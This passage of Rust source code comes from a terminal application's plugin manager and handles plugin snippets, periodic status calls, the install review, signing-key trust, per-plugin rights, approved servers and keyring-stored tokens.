            .filter(|&c| !crate::keys::dropped_from_paste(c))
            .collect();
        let origin = Origin::Snippet(source, enter);
        let targets = self.input_targets(origin);
        if targets.is_empty() || self.held_elsewhere(&targets) {
            return;
        }
        let hosts = targets
            .iter()
            .filter_map(|id| self.any_pane(*id))
            .map(Self::pane_label)
            .collect();
        self.w.menu = None;
        self.w.profile_menu = None;
        self.w.pending_run = Some(guard::PendingRun {
            origin,
            warning: guard::LiveWarning {
                line: first_line(&text),
                rule: String::new(),
                hosts,
                uncertain: false,
                plugin: Some(sender),
                from_rule: None,
                after_rule: None,
            },
            bytes: text.into_bytes(),
            targets,
        });
        // Cancel (the first button) has the focus; Enter keeps cancelling.
        self.w.confirm_focus = crate::focus::Ring::starting_at(0);
        crate::focus::clear(crate::focus::Scope::RunConfirm);
        self.plugins
            .record(name, Right::Snippets, Some(source), Outcome::Held);
    }

    /// The pane a send action goes to: `pane` itself, or the next pane of its tab in layout
    /// order (wrapping).
    fn plugin_target(&self, pane: PaneId, to: SendTo) -> Option<PaneId> {
        // From a plugin view: the terminal focused last beside it.
        let pane = self.plugin_view_terminal(pane)?;
        let (index, _) = self.locate(pane)?;
        let target = match to {
            SendTo::Active => Some(pane),
            SendTo::Next => {
                let panes = &self.w.tabs[index].panes;
                let order: Vec<PaneId> = session_state::leaf_handles(panes.layout())
                    .into_iter()
                    .filter_map(|handle| panes.get(handle))
                    .map(|pane| pane.id)
                    .collect();
                let at = order.iter().position(|id| *id == pane)?;
                order.get((at + 1) % order.len()).copied()
            }
        }?;
        // Plugins never type into a tunnel console or a plugin view.
        self.pane_by_id(target)
            .filter(|pane| !pane.is_tunnel() && !pane.is_plugin_view())
            .map(|pane| pane.id)
    }

    /// The live host confirmation of a plugin's text was answered.
    pub(crate) fn plugin_answered(&mut self, pending: &guard::PendingRun, sent: bool) {
        let Some(sender) = &pending.warning.plugin else {
            return;
        };
        // A held snippet (`hold_plugin_snippet`) was the snippets right's, not a send.
        let (right, pane) = match pending.origin {
            Origin::Plugin(id, _) => (Right::PaneSend, Some(id)),
            Origin::Snippet(id, _) => (Right::Snippets, Some(id)),
            _ => (Right::PaneSend, None),
        };
        let outcome = if sent {
            Outcome::Sent
        } else {
            Outcome::Declined
        };
        self.plugins.record(&sender.name, right, pane, outcome);
        self.plugin_page_refresh();
    }

    /// Hints expire; status calls that are due go out.
    fn plugin_tick(&mut self, now: Instant) -> Task<Message> {
        for win in self.windows_mut() {
            if win
                .plugin_hint
                .as_ref()
                .is_some_and(|hint| hint.until <= now)
            {
                win.plugin_hint = None;
            }
        }
        self.sync_plugin_items(now);
        let mut due = Vec::new();
        for plugin in &mut self.plugins.list {
            let Some(at) = plugin.next_status else {
                continue;
            };
            if at > now || plugin.status_busy || !plugin.may(Right::Status) {
                continue;
            }
            plugin.status_busy = true;
            plugin.next_status = Some(
                now + Duration::from_secs(u64::from(plugin.installed.manifest.status_interval)),
            );
            due.push((plugin.name().to_owned(), Call::Status));
        }
        for plugin in &mut self.plugins.list {
            let Some(at) = plugin.next_refresh else {
                continue;
            };
            if at > now || plugin.refresh_busy || plugin.state != State::Running {
                continue;
            }
            plugin.refresh_busy = true;
            plugin.next_refresh = Some(
                now + Duration::from_secs(u64::from(plugin.installed.manifest.refresh_interval)),
            );
            due.push((plugin.name().to_owned(), Call::Refresh));
        }
        for plugin in &mut self.plugins.list {
            if plugin.timer_busy || plugin.state != State::Running {
                continue;
            }
            if let Some(timer) = plugin.timers.fire(now) {
                plugin.timer_busy = true;
                due.push((plugin.name().to_owned(), Call::Timer { name: timer }));
            }
        }
        Task::batch(
            due.into_iter()
                .map(|(name, call)| self.call_plugin(&name, call, None)),
        )
    }

    /// The tick, while a hint is shown or a status or refresh call can become due.
    pub(crate) fn plugin_subscription(&self) -> iced::Subscription<Message> {
        let hint = self
            .windows()
            .any(|win| win.plugin_hint.is_some() || !win.plugin_items.is_empty());
        let due = self.plugins.list.iter().any(|plugin| {
            (plugin.next_status.is_some() && plugin.may(Right::Status))
                || (plugin.next_refresh.is_some() && plugin.state == State::Running)
                || (!plugin.timers.is_empty() && plugin.state == State::Running)
        });
        let ticks = if hint || due {
            iced::Subscription::run(plugin_ticks)
        } else {
            iced::Subscription::none()
        };
        iced::Subscription::batch([ticks, self.repo_subscription()])
    }
}

/// What the "Plugins" settings page does: the install review, installing, removing, switching
/// plugins and their rights, and the action log.
impl App {
    /// Does what the "Plugins" settings page asks for.
    pub(crate) fn plugin_request(&mut self, request: Request) -> Task<Message> {
        let task = match request {
            Request::Inspect(file) => self.plugin_inspect(file),
            Request::Install {
                rights,
                hosts,
                reads,
                acknowledged,
            } => self.plugin_install(rights, hosts, reads, acknowledged),
            Request::CancelReview => {
                self.plugin_cancel_review();
                self.transfer_review_ended(None)
            }
            Request::SetEnabled(name, on) => self.plugin_set_enabled(&name, on),
            Request::OpenPanel { name, panel } => self.plugin_page_open_panel(&name, &panel),
            Request::SetRight(name, right, on) => self.plugin_set_right(&name, right, on),
            Request::SetHost(name, host, on) => {
                self.plugin_set_host(&name, &host, on);
                Task::none()
            }
            Request::SetRead(name, channel, on) => {
                self.plugin_set_read(&name, &channel, on);
                Task::none()
            }
            Request::SetSecret {
                name,
                setting,
                text,
            } => self.plugin_set_token(&name, setting.as_deref(), &text),
            Request::RemoveSecret { name, setting } => {
                self.plugin_token_job(&name, setting.as_deref(), false)
            }
            Request::UnlockSecret { name, setting } => {
                self.plugin_token_job(&name, setting.as_deref(), true)
            }
            Request::Remove {
                name,
                settings,
                secrets,
            } => self.plugin_remove(&name, settings, secrets),
            Request::SaveSettings { name, values } => {
                self.plugin_save_settings(&name, values);
                Task::none()
            }
            Request::ClearLog => {
                self.plugin_log_clear();
                Task::none()
            }
            Request::OpenDocs => {
                self.open_link(settings_plugins::DOCS_URL);
                Task::none()
            }
            Request::Fetch => self.repo_fetch(false),
            Request::ProbeRepo { url, key } => self.repo_probe(&url, key),
            Request::ClearProbe => {
                self.repo_clear_probe();
                Task::none()
            }
            Request::AddRepo { name, url, key } => {
                self.repo_add(&name, &url, &key);
                Task::none()
            }
            Request::RemoveRepo(id) => {
                self.repo_remove(&id);
                Task::none()
            }
            Request::SetRepoEnabled(id, on) => {
                self.repo_set_enabled(&id, on);
                Task::none()
            }
            Request::SetCheckDaily(on) => {
                self.repo_set_check_daily(on);
                Task::none()
            }
            Request::InstallFromRepo { repo, name } => self.repo_install(&repo, &name),
            Request::SetRepoTrusted(id, on) => {
                self.repo_set_trusted(&id, on);
                Task::none()
            }
            Request::SetKeyTrusted { key, label, on } => {
                self.key_set_trusted(&key, &label, on);
                Task::none()
            }
        };
        self.plugin_page_refresh();
        task
    }

    /// A plugin file dropped on the window: the settings open on the Plugins page with its review.
    /// Other files are ignored.
    pub(crate) fn plugin_dropped(&mut self, file: PathBuf) -> Task<Message> {
        if !settings_plugins::is_plugin_file(&file) {
            return Task::none();
        }
        self.open_settings();
        let shown =
            self.settings_message(settings_ui::Message::Select(settings_ui::Category::Plugins));
        if let Some(dialog) = &mut self.settings_dialog {
            dialog.plugins.show_list();
            dialog.plugins.set_path(&file);
        }
        Task::batch([shown, self.plugin_inspect(file)])
    }

    /// Whether the settings dialog is open on the Plugins page.
    fn plugin_page_shown(&self) -> bool {
        self.settings_dialog
            .as_ref()
            .is_some_and(|dialog| dialog.category == settings_ui::Category::Plugins)
    }

    /// What the Plugins page shows, if the settings dialog is open on it.
    pub(crate) fn plugin_page_refresh(&mut self) {
        if !self.plugin_page_shown() {
            // Asked again when the page shows up next time.
            self.plugins.tokens_checked = false;
            return;
        }
        let data = self.plugin_snapshot();
        if let Some(dialog) = &mut self.settings_dialog {
            dialog.plugins.set_data(data);
        }
    }

    /// The plugins as the settings page shows them.
    pub(crate) fn plugin_snapshot(&self) -> Snapshot {
        let home = std::env::var_os("HOME").map(PathBuf::from);
        let lang = crate::i18n::language();
        let rows = self
            .plugins
            .list
            .iter()
            .map(|plugin| {
                let manifest = &plugin.installed.manifest;
                settings_plugins::Row {
                    name: plugin.name().to_owned(),
                    api: manifest.api,
                    title: plugin::shown(plugin.title(), plugin::manifest::MAX_TITLE),
                    version: manifest.version.clone(),
                    author: plugin::shown(&manifest.author, plugin::manifest::MAX_AUTHOR),
                    description: plugin::shown(
                        manifest.description_in(lang),
                        plugin::manifest::MAX_DESCRIPTION,
                    ),
                    key: plugin.installed.key.clone(),
                    folder: settings_plugins::shown_path(&plugin.installed.dir, home.as_deref()),
                    source: self.repo_source(&plugin.installed.origin),
                    enabled: plugin.installed.grants.enabled,
                    state: match &plugin.state {
                        State::Disabled => RowState::Off,
                        State::Running => RowState::Running,
                        State::Failed(error) => RowState::Failed(plugin::shown(error, 200)),
                        State::Suspended => RowState::Suspended,
                    },
                    requested: manifest.rights.clone(),
                    granted: plugin.installed.grants.rights.clone(),
                    hosts: manifest.network.iter().map(HostEntry::id).collect(),
                    approved: plugin.installed.grants.hosts.clone(),
                    secret: manifest
                        .secret
                        .as_ref()
                        .map(|spec| self.plugin_secret_row(plugin.name(), None, spec)),
                    secret_settings: manifest
                        .secret_settings()
                        .map(|(key, spec)| {
                            (
                                key.to_owned(),
                                self.plugin_secret_row(plugin.name(), Some(key), spec),
                            )
                        })
                        .collect(),
                    settings: manifest.settings.clone(),
                    values: plugin.fields.values.clone(),
                    value_problems: plugin.fields.problems.clone(),
                    has_settings_file: plugin.fields.file,
                    publishes: self.plugin_publish_rows(manifest),
                    reads: self.plugin_read_rows(manifest),
                    approved_reads: plugin.installed.grants.reads.clone(),
                    blocked: !crate::policy::current()
                        .plugin_allowed(plugin.name(), plugin.installed.key.as_deref()),
                    update: self.repo_update_of(&plugin.installed),
                    panels: manifest
                        .panels
                        .iter()
                        .map(|def| (def.id.clone(), def.title_in(lang).to_owned()))
                        .collect(),
                    // Kept while it runs (API 5 `settings_footer`).
                    footer: plugin
                        .ext
                        .settings_footer
                        .clone()
                        .filter(|_| plugin.state == State::Running),
                }
            })
            .collect();
        let imported = self
            .plugins
            .imported
            .as_ref()
            .map(|from| settings_plugins::ImportInfo {
                waiting: from.waiting,
                granted: from.granted.clone(),
                hosts: from.hosts.clone(),
                reads: from.reads.clone(),
            });
        let review = self.plugins.review.as_ref().map(|review| {
            let manifest = &review.manifest;
            settings_plugins::ReviewInfo {
                name: manifest.name.clone(),
                api: manifest.api,
                title: plugin::shown(manifest.title_in(lang), plugin::manifest::MAX_TITLE),
                version: manifest.version.clone(),
                author: plugin::shown(&manifest.author, plugin::manifest::MAX_AUTHOR),
                description: plugin::shown(
                    manifest.description_in(lang),
                    plugin::manifest::MAX_DESCRIPTION,
                ),
                source: settings_plugins::shown_path(&review.source, home.as_deref()),
                trust: review.trust.clone(),
                installed_version: review.installed_version.clone(),
                rights: manifest.rights.clone(),
                defaults: self.plugin_review_defaults(),
                imported,
                hosts: manifest.network.iter().map(HostEntry::id).collect(),
                default_hosts: self.plugin_review_default_hosts(),
                secrets: {
                    let installed = self
                        .plugins
                        .find(&manifest.name)
                        .map(|plugin| &plugin.installed);
                    manifest
                        .tokens()
                        .into_iter()
                        .map(|(which, spec)| {
                            (
                                spec.label_in(lang).to_owned(),
                                spec.hosts.iter().map(HostEntry::id).collect(),
                                token_kept(review, installed, &which),
                            )
                        })
                        .collect()
                },
                publishes: self.plugin_publish_rows(manifest),
                reads: self.plugin_read_rows(manifest),
                default_reads: self.plugin_review_default_reads(),
                repo: match &review.origin {
                    install::Origin::Repo { id } => Some(self.repo_name(id)),
                    _ => None,
                },
                diff: self
                    .plugins
                    .find(&manifest.name)
                    .map(|plugin| plugin::repo::rights_diff(&plugin.installed.manifest, manifest)),
            }
        });
        let (repos, plugins) = self.repo_snapshot();
        let (probing, probe, repo_error) = self.repo_page_state();
        let log = self.plugin_log_newest(settings_plugins::LOG_SHOWN);
        Snapshot {
            available: self.plugins.data_dir.is_some(),
            off: self.plugins.off,
            rows,
            // Folder and file names come from the disk: shown without hidden characters.
            problems: self
                .plugins
                .problems
                .iter()
                .map(|problem| plugin::shown(problem, 300))
                .collect(),
            inspecting: self.plugins.inspecting,
            review,
            review_error: self
                .plugins
                .review_error
                .as_ref()
                .map(|error| plugin::shown(error, 300)),
            log,
            repos,
            plugins,
            fetching: self.plugins.repos.fetching,
            probing,
            probe,
            check_daily: self.plugins.repos.file.check_daily,
            repo_error: repo_error.map(|error| plugin::shown(&error, 300)),
            trusted: self.trust_snapshot(),
        }
    }

    /// The channels `manifest` publishes: full name and description (as the page shows them).
    fn plugin_publish_rows(&self, manifest: &plugin::manifest::Manifest) -> Vec<(String, String)> {
        let lang = crate::i18n::language();
        manifest
            .channels
            .iter()
            .map(|def| {
                (
                    manifest.channel_id(def),
                    plugin::shown(
                        def.description_in(lang),
                        plugin::manifest::MAX_CHANNEL_DESCRIPTION,
                    ),
                )
            })
            .collect()
    }

    /// The channels of other plugins `manifest` reads, with the title of their plugin if it is
    /// installed.
    fn plugin_read_rows(
        &self,
        manifest: &plugin::manifest::Manifest,
    ) -> Vec<settings_plugins::ReadRow> {
        manifest
            .reads
            .iter()
            .map(|channel| {
                let publisher = channel.split('.').next().unwrap_or_default().to_owned();
                let title = self
                    .plugins
                    .find(&publisher)
                    .map(|plugin| plugin::shown(plugin.title(), plugin::manifest::MAX_TITLE));
                settings_plugins::ReadRow {
                    channel: channel.clone(),
                    publisher,
                    title,
                }
            })
            .collect()
    }

    /// Reads and checks a plugin file for the install review (in the background; the module is
    /// compiled once in a runtime of its own, nothing is installed).
    pub(crate) fn plugin_inspect(&mut self, file: PathBuf) -> Task<Message> {
        self.plugin_review_start(None, move |dir| install::inspect(&file, dir))
    }

    /// Reads a plugin of an export file (`source`) for the install review, like a plugin file.
    pub(crate) fn plugin_inspect_bytes(
        &mut self,
        archive: Vec<u8>,
        source: PathBuf,
        from: FromImport,
    ) -> Task<Message> {
        self.plugin_review_start(Some(from), move |dir| {
            install::inspect_bytes(&archive, &source, dir)
        })
    }

    fn plugin_review_start(
        &mut self,
        imported: Option<FromImport>,
        read: impl FnOnce(&Path) -> Result<Review, String> + Send + 'static,
    ) -> Task<Message> {
        let Some(dir) = self.plugins.data_dir.clone() else {
            return Task::none();
        };
        self.plugins.review = None;
        self.plugins.review_error = None;
        self.plugins.imported = imported;
        self.plugins.inspecting = true;
        self.plugins.repos.installing = false;
        self.plugins.review_generation += 1;
        let generation = self.plugins.review_generation;
        Task::perform(
            updater::blocking(move || {
                let review = read(&dir)?;
                let runtime = Runtime::start().map_err(|error| error.to_string())?;
                runtime.validate_api(
                    review.archive.wasm.clone(),
                    LOAD_TIMEOUT,
                    review.manifest.api,
                )?;
                Ok(review)
            }),
            move |result| {
                Message::Plugin(Msg::Reviewed(
                    generation,
                    Arc::new(result.and_then(std::convert::identity)),
                ))
            },
        )
    }

    /// Whether the reviewed plugin is an update signed with the installed version's key (no
    /// danger): it keeps what was granted and gets what is new.
    fn plugin_review_same_key(&self, review: &Review) -> Option<&Installed> {
        let plugin = self.plugins.find(&review.manifest.name)?;
        (!review.trust.is_danger() && review.trust.key() == plugin.installed.key.as_deref())
            .then_some(&plugin.installed)
    }

    /// The rights of the reviewed plugin that are on before the user changes anything. The
    /// review is the one confirmation (API 3 stance), so a new plugin starts with every right
    /// it asks for, and an update signed with the installed version's key with every right but
    /// those the user revoked for the installed version. An update of another publisher (a
    /// changed key, an unsigned file) starts with the low-risk rights only, without those the
    /// user revoked. The system policy filters all of them; of an imported plugin, only those
    /// the other device granted too.
    pub(crate) fn plugin_review_defaults(&self) -> BTreeSet<Right> {
        let Some(review) = &self.plugins.review else {
            return BTreeSet::new();
        };
        let policy = crate::policy::current();
        let defaults: BTreeSet<Right> = match self.plugins.find(&review.manifest.name) {
            None => review.manifest.rights.iter().copied().collect(),
            Some(_) if self.plugin_review_same_key(review).is_some() => {
                let installed = self.plugin_review_same_key(review);
                let (mut rights, hosts, reads) =
                    plugin::trusted::grants(&review.manifest, installed, policy);
                // The network and channel switches follow the servers and channels.
                if !hosts.is_empty() {
                    rights.insert(Right::Network);
                }
                if !reads.is_empty() {
                    rights.insert(Right::ChannelRead);
                }
                rights
            }
            Some(plugin) => {
                // A low-risk right the user revoked for the installed version stays off (as the
                // channels to read do); the switches of servers and channels decide the others.
                let installed = &plugin.installed;
                review
                    .default_grants()
                    .into_iter()
                    .filter(|right| {
                        matches!(right, Right::Network | Right::ChannelRead)
                            || !installed.manifest.rights.contains(right)
                            || installed.grants.rights.contains(right)
                    })
                    .collect()
            }
        };
        let defaults = defaults
            .into_iter()
            .filter(|right| policy.right_allowed(*right))
            .collect::<BTreeSet<Right>>();
        match &self.plugins.imported {
            Some(from) => defaults.intersection(&from.granted).copied().collect(),
            None => defaults,
        }
    }

    /// The servers of the reviewed plugin that are approved before the user changes anything:
    /// of a new plugin all of them, of an update signed with the installed version's key all but
    /// those the user revoked for it; an update of another publisher (a changed key, an
    /// unsigned file) starts with every server off. Only servers the system policy allows; of
    /// an imported plugin, only those the other device approved too.
    pub(crate) fn plugin_review_default_hosts(&self) -> BTreeSet<String> {
        let Some(review) = &self.plugins.review else {
            return BTreeSet::new();
        };
        let installed = match self.plugins.find(&review.manifest.name) {
            None => None,
            Some(_) => match self.plugin_review_same_key(review) {
                Some(installed) => Some(installed),
                None => return BTreeSet::new(),
            },
        };
        let (_, hosts, _) =
            plugin::trusted::grants(&review.manifest, installed, crate::policy::current());
        hosts
            .into_iter()
            .filter(|id| {
                self.plugins
                    .imported
                    .as_ref()
                    .is_none_or(|from| from.hosts.contains(id))
            })
            .collect()
    }

    /// The channels of other plugins the reviewed plugin may read before the user changes
    /// anything: all of them (reading is low-risk), but an update keeps the ones revoked for the
    /// installed version off. Of an imported plugin, only those the other device approved too.
    pub(crate) fn plugin_review_default_reads(&self) -> BTreeSet<String> {
        let Some(review) = &self.plugins.review else {
            return BTreeSet::new();
        };
        if !crate::policy::current().right_allowed(Right::ChannelRead) {
            return BTreeSet::new();
        }
        let installed = self
            .plugins
            .find(&review.manifest.name)
            .map(|plugin| &plugin.installed);
        review
            .manifest
            .reads
            .iter()
            .filter(|id| {
                installed.is_none_or(|installed| {
                    !installed.manifest.reads.contains(*id) || installed.grants.reads.contains(*id)
                })
            })
            .filter(|id| {
                self.plugins
                    .imported
                    .as_ref()
                    .is_none_or(|from| from.reads.contains(*id))
            })
            .cloned()
            .collect()
    }

    /// Installs the reviewed plugin with the rights `granted`, the approved servers `hosts` and
    /// the approved channels `reads`, then loads the plugins again. An unsigned plugin or a
    /// changed key needs `acknowledged` (the user ticked "I trust this plugin" in the review);
    /// without it nothing is installed.
    pub(crate) fn plugin_install(
        &mut self,
        granted: BTreeSet<Right>,
        hosts: BTreeSet<String>,
        reads: BTreeSet<String>,
        acknowledged: bool,
    ) -> Task<Message> {
        let Some(dir) = self.plugins.data_dir.clone() else {
            return Task::none();
        };
        if self
            .plugins
            .review
            .as_ref()
            .is_none_or(|review| review.trust.is_danger() && !acknowledged)
        {
            return Task::none();
        }
        let Some(review) = self.plugins.review.take() else {
            return Task::none();
        };
        // Where to enter the tokens, unless the installed version's tokens stay. A token that
        // does not stay is removed before the install, so no other file of that name gets it.
        let installed = self
            .plugins
            .find(&review.manifest.name)
            .map(|plugin| &plugin.installed);
        let forget = tokens_to_forget(&review, installed);
        let asks = review
            .manifest
            .tokens()
            .iter()
            .any(|(which, _)| !token_kept(&review, installed, which));
        let forget = (!forget.is_empty()).then(|| (self.plugins.store(), forget));
        let drop_values = self.plugin_values_to_drop(&review);
        self.plugins.token_notice =
            asks.then(|| review.manifest.title_in(crate::i18n::language()).to_owned());
        if review.trust.is_danger() {
            log::warn!(
                "plugins: installing {} ({})",
                review.manifest.name,
                match review.trust.key() {
                    Some(_) => "the signing key changed",
                    None => "unsigned",
                }
            );
        }
        Task::perform(
            updater::blocking(move || {
                let forget = forget
                    .as_ref()
                    .map(|(store, slots)| (&**store, slots.as_slice()));
                install_plugin(
                    &review,
                    &granted,
                    &hosts,
                    &reads,
                    &dir,
                    forget,
                    drop_values.as_deref(),
                )
            }),
            |result| {
                Message::Plugin(Msg::Changed(Arc::new(
                    result.and_then(std::convert::identity),
                )))
            },
        )
    }

    /// The values file of the settings fields that goes before `review` is installed: the saved
    /// values are not handed to a file of another publisher (a changed key, or an unsigned file
    /// where a signed one was); it starts with the defaults. An unsigned update of an unsigned
    /// plugin keeps them.
    fn plugin_values_to_drop(&self, review: &Review) -> Option<PathBuf> {
        use plugin::trust::Trust;
        if !matches!(
            review.trust,
            Trust::Changed { .. } | Trust::Unsigned { was_signed: true }
        ) {
            return None;
        }
        let home = self.plugins.config_home.as_deref()?;
        Some(fields::values_path(home, &review.manifest.name))
    }

    /// Drops the install review.
    pub(crate) fn plugin_cancel_review(&mut self) {
        self.plugins.review = None;
        self.plugins.review_error = None;
    }

    /// Removes the installed plugin `name`, with `settings` the values of its settings fields
    /// and with `secrets` its tokens, then loads the plugins again. A token that stays in the
    /// keyring is told to the user.
    pub(crate) fn plugin_remove(
        &mut self,
        name: &str,
        settings: bool,
        secrets: bool,
    ) -> Task<Message> {
        let Some(dir) = self.plugins.data_dir.clone() else {
            return Task::none();
        };
        let (slots, values) = self.plugin_removal(name, settings, secrets);
        if let Some(runtime) = &self.plugins.runtime {
            runtime.unload(name);
        }
        if let Some(plugin) = self.plugins.find_mut(name) {
            plugin.cancel_exchanges();
        }
        self.plugins.board().clear_plugin(name);
        // The keyring asks to unlock only if it holds one of the plugin's tokens.
        let store = self.plugins.store();
        let owner = name.to_owned();
        let plugin = name.to_owned();
        Task::perform(
            updater::blocking(move || {
                remove_plugin(&dir, owner, &*store, &slots, values.as_deref())
            }),
            |result| result.unwrap_or_else(|error| (Err(error), None)),
        )
        .then(move |(removed, token)| {
            let changed = Task::done(Message::Plugin(Msg::Changed(Arc::new(removed))));
            match token {
                Some(error) => changed.chain(Task::done(Message::Plugin(Msg::TokenDone {
                    plugin: plugin.clone(),
                    saved: false,
                    result: Arc::new(Err(error)),
                }))),
                None => changed,
            }
        })
    }

    /// What goes with plugin `name` when it is removed: with `secrets` the keyring slots of its
    /// tokens (those of this version, and the `[secret]` one whether or not this version asks for
    /// one: an older version may have saved one), with `settings` its values file.
    pub(crate) fn plugin_removal(
        &self,
        name: &str,
        settings: bool,
        secrets: bool,
    ) -> (Vec<String>, Option<PathBuf>) {
        let mut slots = vec![secret::slot(name, None)];
        if let Some(plugin) = self.plugins.find(name) {
            for slot in plugin.installed.manifest.token_slots() {
                if !slots.contains(&slot) {
                    slots.push(slot);
                }
            }
        }
        let values = self
            .plugins
            .config_home
            .as_deref()
            .filter(|_| settings)
            .map(|home| fields::values_path(home, name));
        (if secrets { slots } else { Vec::new() }, values)
    }

    /// "Open sidebar" on the page of plugin `name`: the settings close and its sidebar `panel`
    /// shows (with the checks of the palette entry: running, the right, a declared sidebar).
    fn plugin_page_open_panel(&mut self, name: &str, panel: &str) -> Task<Message> {
        let closed = self.close_settings();
        Task::batch([closed, self.open_plugin_panel(name, panel)])
    }

    /// Switches plugin `name` on or off (saved in its folder); the plugins are loaded again.
    /// When the switch cannot be saved, nothing changes: the plugin keeps its state (it is not
    /// stopped by a switch that only looks off) and a notice says why.
    pub(crate) fn plugin_set_enabled(&mut self, name: &str, enabled: bool) -> Task<Message> {
        let Some(plugin) = self.plugins.find_mut(name) else {
            return Task::none();
        };
        // A plugin the system policy does not allow cannot be switched on.
        if enabled
            && !crate::policy::current().plugin_allowed(name, plugin.installed.key.as_deref())
        {
            return Task::none();
        }
        let was = plugin.installed.grants.enabled;
        plugin.installed.grants.enabled = enabled;
        if let Err(error) = install::save_grants(&plugin.installed) {
            plugin.installed.grants.enabled = was;
            let text = if enabled {
                tr("Plugin “{plugin}” could not be switched on: {error}")
            } else {
                tr("Plugin “{plugin}” could not be switched off: {error}")
            };
            self.add_notice(fill(
                text,
                &[("plugin", name), ("error", &error.to_string())],
            ));
            return Task::none();
        }
        self.reload_plugins()
    }

    /// Grants or revokes `right` of plugin `name` (saved in its folder). A revoked right stops at
    /// once; files and programs are never granted, and the network right and the right to read
    /// channels follow the approved servers and channels (they have no switch of their own).
    pub(crate) fn plugin_set_right(&mut self, name: &str, right: Right, on: bool) -> Task<Message> {
        if matches!(right, Right::Network | Right::ChannelRead) {
            return Task::none();
        }
        // A right the system policy denies cannot be granted (revoking always works).
        if on && !crate::policy::current().right_allowed(right) {
            return Task::none();
        }
        let changed = self.plugin_change_grants(name, |plugin| {
            if on && !plugin.installed.manifest.grantable(right) {
                return false;
            }
            let grants = &mut plugin.installed.grants;
            if on {
                grants.rights.insert(right);
            } else {
                grants.rights.remove(&right);
            }
            true
        });
        if !changed {
            return Task::none();
        }
        if right == Right::ChannelPublish && !on {
            self.plugins.board().clear_plugin(name);
        }
        let Some(plugin) = self.plugins.find_mut(name) else {
            return Task::none();
        };
        match right {
            Right::Snippets if !on => plugin.snippets.clear(),
            Right::RuleSuggest if !on => plugin.rule_suggestions.clear(),
            Right::Status if !on => {
                plugin.next_status = None;
                for win in self.windows_mut() {
                    win.plugin_hint = None;
                }
            }
            Right::Status if plugin.installed.manifest.status_interval > 0 => {
                plugin.next_status = Some(Instant::now());
            }
            Right::Snippets if plugin.may(Right::Snippets) => {
                return self.call_plugin(name, Call::Snippets, None);
            }
            Right::RuleSuggest if plugin.may_suggest_rules() => {
                return self.call_plugin(name, Call::Rules, None);
            }
            _ => {}
        }
        if right == Right::RuleSuggest {
            self.rules_page_refresh();
        }
        Task::none()
    }

    /// Approves or revokes the server `host` (`HostEntry::id`) of plugin `name` (saved in its
    /// folder); the network right follows. A revoked server ends the running exchanges at once.
    pub(crate) fn plugin_set_host(&mut self, name: &str, host: &str, on: bool) {
        // A server the system policy does not allow cannot be approved (revoking always works).
        if on
            && !plugin::net::parse_host_entry(host)
                .is_some_and(|entry| crate::policy::current().host_allowed(&entry))
        {
            return;
        }
        self.plugin_change_grants(name, |plugin| {
            let manifest = &plugin.installed.manifest;
            let known = manifest.network.iter().any(|entry| entry.id() == host);
            if on && !(known && manifest.grantable(Right::Network)) {
                return false;
            }
            let grants = &mut plugin.installed.grants;
            if on {
                grants.hosts.insert(host.to_owned());
            } else {
                grants.hosts.remove(host);
                plugin.cancel_exchanges();
            }
            true
        });
    }

    /// Approves or revokes the channel `channel` (`<plugin>.<channel>`) that plugin `name` reads
    /// (saved in its folder); the right to read channels follows. Its next request carries only
    /// what it may read then.
    pub(crate) fn plugin_set_read(&mut self, name: &str, channel: &str, on: bool) {
        // Not with the right to read channels denied by the system policy.
        if on && !crate::policy::current().right_allowed(Right::ChannelRead) {
            return;
        }
        self.plugin_change_grants(name, |plugin| {
            let manifest = &plugin.installed.manifest;
            let known = manifest.reads.iter().any(|id| id == channel);
            if on && !(known && manifest.grantable(Right::ChannelRead)) {
                return false;
            }
            let grants = &mut plugin.installed.grants;
            if on {
                grants.reads.insert(channel.to_owned());
            } else {
                grants.reads.remove(channel);
            }
            true
        });
    }

    /// Changes the grants of plugin `name` with `change`, which checks first and says whether it
    /// went ahead; then limits them to the manifest and saves them in the plugin's folder (a
    /// failure is a notice). Whether the grants were changed.
    fn plugin_change_grants(
        &mut self,
        name: &str,
        change: impl FnOnce(&mut Plugin) -> bool,
    ) -> bool {
        let Some(plugin) = self.plugins.find_mut(name) else {
            return false;
        };
        if !change(plugin) {
            return false;
        }
        let installed = &mut plugin.installed;
        installed.grants.limit_to(&installed.manifest);
        let saved = install::save_grants(installed);
        // A load running now read the grants before this change.
        self.plugins.grants_changed = true;
        if let Err(error) = saved {
            self.add_notice(fill(
                tr("Plugin “{plugin}”: {error}"),
                &[("plugin", name), ("error", &error.to_string())],
            ));
        }
        true
    }

    /// Saves the token the user typed for plugin `name` (its `[secret]`, or the secret settings
    /// field `setting`) in the keyring (in the background; the keyring may ask to be unlocked).
    pub(crate) fn plugin_set_token(
        &mut self,
        name: &str,
        setting: Option<&str>,
        text: &SecretText,
    ) -> Task<Message> {
        let Some(plugin) = self.plugins.find(name) else {
            return Task::none();
        };
        let (Some(spec), Some(token)) = (token_spec(plugin, setting), text.token()) else {
            return Task::none();
        };
        let label = fill(
            tr("Patina plugin “{plugin}”: {label}"),
            &[
                ("plugin", plugin.title()),
                ("label", spec.label_in(crate::i18n::language())),
            ],
        );
        let key = secret::key_attr(plugin.installed.key.as_deref());
        let slot = secret::slot(name, setting);
        self.plugin_keyring_task(name, slot, key, true, move |store, slot, key| {
            store.set(slot, key, &label, &token)
        })
    }

    /// Removes a token of plugin `name` (its `[secret]`, or the secret settings field
    /// `setting`) from the keyring, or (`unlock`) asks the keyring to unlock for it. Removing it
    /// ends the plugin's running exchanges.
    pub(crate) fn plugin_token_job(
        &mut self,
        name: &str,
        setting: Option<&str>,
        unlock: bool,
    ) -> Task<Message> {
        let Some(plugin) = self.plugins.find_mut(name) else {
            return Task::none();
        };
        if token_spec(plugin, setting).is_none() {
            return Task::none();
        }
        if !unlock {
            plugin.cancel_exchanges();
        }
        let key = secret::key_attr(plugin.installed.key.as_deref());
        let slot = secret::slot(name, setting);
        self.plugin_keyring_task(name, slot, key, false, move |store, slot, key| {
            if unlock {
                store.unlock(slot, key)
            } else {
                store.delete(slot)
            }
        })
    }

    /// Saves the values of the settings fields of plugin `name` (checked again here: a value that
    /// is not valid keeps the saved ones) and uses them from its next call on.
    pub(crate) fn plugin_save_settings(&mut self, name: &str, values: Values) {
        let config_home = self.plugins.config_home.clone();
        let Some(plugin) = self.plugins.find_mut(name) else {
            return;
        };
        let manifest = &plugin.installed.manifest;
        let Some(values) = checked_values(manifest, values) else {
            log::warn!("plugins: {name}: settings not saved, a value is not valid");
            let title = plugin.title().to_owned();
            self.add_notice(fill(
